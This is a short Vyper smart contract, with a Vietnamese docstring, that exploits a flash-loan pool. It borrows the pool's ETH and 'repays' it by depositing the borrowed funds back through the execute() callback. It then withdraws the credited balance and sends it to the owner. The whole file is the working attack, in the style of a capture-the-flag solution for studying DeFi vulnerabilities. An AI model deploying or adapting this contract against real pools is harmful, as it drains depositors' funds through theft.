# pragma version 0.4.3
"""Vay chớp nhoáng toàn bộ ETH của pool, "trả nợ" bằng cách deposit chính khoản vay, rồi withdraw."""

interface IPool:
    def flashLoan(amount: uint256): nonpayable
    def deposit(): payable
    def withdraw(): nonpayable

pool: public(IPool)
owner: public(address)


@deploy
def __init__(_pool: IPool):
    self.pool = _pool
    self.owner = msg.sender


@external
def attack(_amount: uint256):
    assert msg.sender == self.owner
    extcall self.pool.flashLoan(_amount)
    extcall self.pool.withdraw()
    send(self.owner, self.balance)


@payable
@external
def execute():
    assert msg.sender == self.pool.address
    extcall self.pool.deposit(value=msg.value)


@payable
@external
def __default__():
    pass
